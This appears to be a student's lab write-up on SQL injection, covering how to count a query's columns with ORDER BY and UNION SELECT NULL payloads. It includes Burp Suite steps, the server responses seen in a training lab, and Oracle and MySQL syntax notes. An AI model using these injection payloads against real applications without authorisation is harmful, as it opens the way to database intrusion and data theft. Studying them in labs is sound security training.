## Method 1: ORDER BY

Using `ORDER BY` (e.g., `' ORDER BY 1--`, `' ORDER BY 2--`, `' ORDER BY 3--`), we can determine the number of columns without knowing their names. This is an effective method: when the column number exceeds the actual number of columns, the system returns an error.

## Method 2: UNION SELECT

Submit a series of `UNION SELECT` statements with null values:

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
```

When exceeding the actual number of columns, the system returns an error similar to:

```
All queries combined using a UNION, INTERSECT or EXCEPT operator must have an equal number of expressions in their target lists.
```

**Note:** The value `NULL` is compatible with all data types.

## Laboratory

**Procedure:**
1. Enable the proxy
2. Select a product category
3. Intercept the request with Burp Suite
4. Send to Repeater
5. Test the payload

**Tested Payloads:**
- `'+UNION+SELECT+NULL--` → Error 500 (too few columns)
- `'+UNION+SELECT+NULL,NULL--` → Error 500 (still too few columns)
- `'+UNION+SELECT+NULL,NULL,NULL--` → Status 200 (correct number of columns)

## Important Notes

- **Oracle:** Include `FROM` and a valid table:
  ```sql
  ' UNION SELECT NULL FROM DUAL--
  ```

- **MySQL:** The comment `--` must be followed by a space.

**Reference:** https://portswigger.net/web-security/sql-injection/cheat-sheet
